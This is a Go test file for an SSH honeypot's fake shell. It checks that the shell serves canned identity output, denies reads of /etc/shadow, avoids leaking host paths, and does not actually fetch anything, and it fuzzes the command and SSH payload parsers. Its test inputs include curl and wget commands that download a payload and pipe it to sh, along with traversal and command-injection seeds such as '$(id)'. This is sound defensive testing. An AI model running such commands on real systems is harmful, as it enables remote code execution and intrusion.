package sshpot

import (
	"strings"
	"testing"
)

func TestShellServesSyntheticIdentity(t *testing.T) {
	sh := synthetic{hostname: "srv-prod-01", username: "deploy"}

	cases := []struct {
		cmd  string
		want string
	}{
		{"whoami", "deploy"},
		{"hostname", "srv-prod-01"},
		{"pwd", "/home/deploy"},
		{"uptime", "load average"},
		{"id", "uid=1000(deploy)"},
	}
	for _, c := range cases {
		out, quit := sh.respond(c.cmd)
		if quit {
			t.Errorf("%q ended the session; it should not", c.cmd)
		}
		if !strings.Contains(out, c.want) {
			t.Errorf("%q -> %q; want it to contain %q", c.cmd, out, c.want)
		}
	}
}

func TestShellRootIdentityDiffers(t *testing.T) {
	sh := synthetic{hostname: "srv-prod-01", username: "root"}
	if out, _ := sh.respond("id"); !strings.Contains(out, "uid=0(root)") {
		t.Errorf("root id -> %q; want uid=0(root)", out)
	}
	if out, _ := sh.respond("pwd"); strings.TrimSpace(out) != "/root" {
		t.Errorf("root pwd -> %q; want /root", out)
	}
}

func TestShellExitQuits(t *testing.T) {
	sh := synthetic{}
	for _, cmd := range []string{"exit", "logout", "quit"} {
		if _, quit := sh.respond(cmd); !quit {
			t.Errorf("%q did not end the session", cmd)
		}
	}
}

func TestShellUnknownCommandIsHonest(t *testing.T) {
	sh := synthetic{}
	// Inventing output for an arbitrary command is how a honeypot gets
	// fingerprinted. "command not found" is both realistic and true.
	out, quit := sh.respond("kubectl get pods")
	if quit {
		t.Error("unknown command ended the session")
	}
	if !strings.Contains(out, "command not found") {
		t.Errorf("unknown command -> %q; want command not found", out)
	}
	if !strings.HasPrefix(out, "kubectl") {
		t.Errorf("unknown command -> %q; want the command echoed back", out)
	}
}

func TestShellShadowIsDenied(t *testing.T) {
	sh := synthetic{}
	// Serving a fake /etc/shadow would be a tell: an unprivileged shell
	// cannot read it, and a honeypot that hands it over is obvious.
	out, _ := sh.respond("cat /etc/shadow")
	if !strings.Contains(out, "Permission denied") {
		t.Errorf("cat /etc/shadow -> %q; want Permission denied", out)
	}
}

func TestShellNeverEchoesHostPaths(t *testing.T) {
	sh := synthetic{hostname: "srv-prod-01", username: "deploy"}
	// Every answer must come from the canned tables, so no response may
	// mention a path that only exists on a developer's machine.
	for _, cmd := range knownCommands() {
		out, _ := sh.respond(cmd)
		for _, leak := range []string{"/Users/", "harshagv", "artex-deception", "/private/tmp"} {
			if strings.Contains(out, leak) {
				t.Errorf("%q leaked %q in its output: %q", cmd, leak, out)
			}
		}
	}
}

func TestShellFetchCommandsDoNotFetch(t *testing.T) {
	sh := synthetic{}
	for _, cmd := range []string{
		"wget http://198.51.100.23/payload.sh",
		"curl -sL http://198.51.100.23/payload.sh | sh",
	} {
		out, quit := sh.respond(cmd)
		if quit {
			t.Errorf("%q ended the session", cmd)
		}
		if !strings.Contains(out, "unable to resolve host") {
			t.Errorf("%q -> %q; want a resolution failure", cmd, out)
		}
	}
}

// FuzzShellRespond checks that no input makes the shell panic. The shell is
// the first thing reached by attacker-controlled bytes, so a panic here is a
// remote crash of the emulator.
func FuzzShellRespond(f *testing.F) {
	for _, seed := range []string{
		"", " ", "whoami", "cat", "cat /etc/passwd", "echo",
		"\x00\x00", strings.Repeat("A", 4096), "cat ../../../../etc/passwd",
		"ls;ls", "$(id)", "`id`", "ls\x00whoami", "日本語",
	} {
		f.Add(seed)
	}
	sh := synthetic{hostname: "srv-prod-01", username: "deploy"}
	f.Fuzz(func(t *testing.T, line string) {
		out, _ := sh.respond(line)
		// Output is written to the client; it must not carry host detail
		// regardless of what came in.
		if strings.Contains(out, "/Users/") || strings.Contains(out, "harshagv") {
			t.Fatalf("input %q produced output leaking host detail: %q", line, out)
		}
	})
}

// FuzzParseStringPayload checks the SSH request payload parsers against
// arbitrary bytes. These run before authentication is complete on some paths,
// so a panic is pre-auth remote denial of service.
func FuzzParseStringPayload(f *testing.F) {
	f.Add([]byte{})
	f.Add([]byte{0, 0, 0, 4, 'l', 's', ' ', '-'})
	f.Add([]byte{0xff, 0xff, 0xff, 0xff})
	f.Add([]byte{0, 0, 0, 100, 'a'})
	f.Fuzz(func(t *testing.T, payload []byte) {
		_ = parseStringPayload(payload)
		_, _, _ = parseEnvRequest(payload)
	})
}
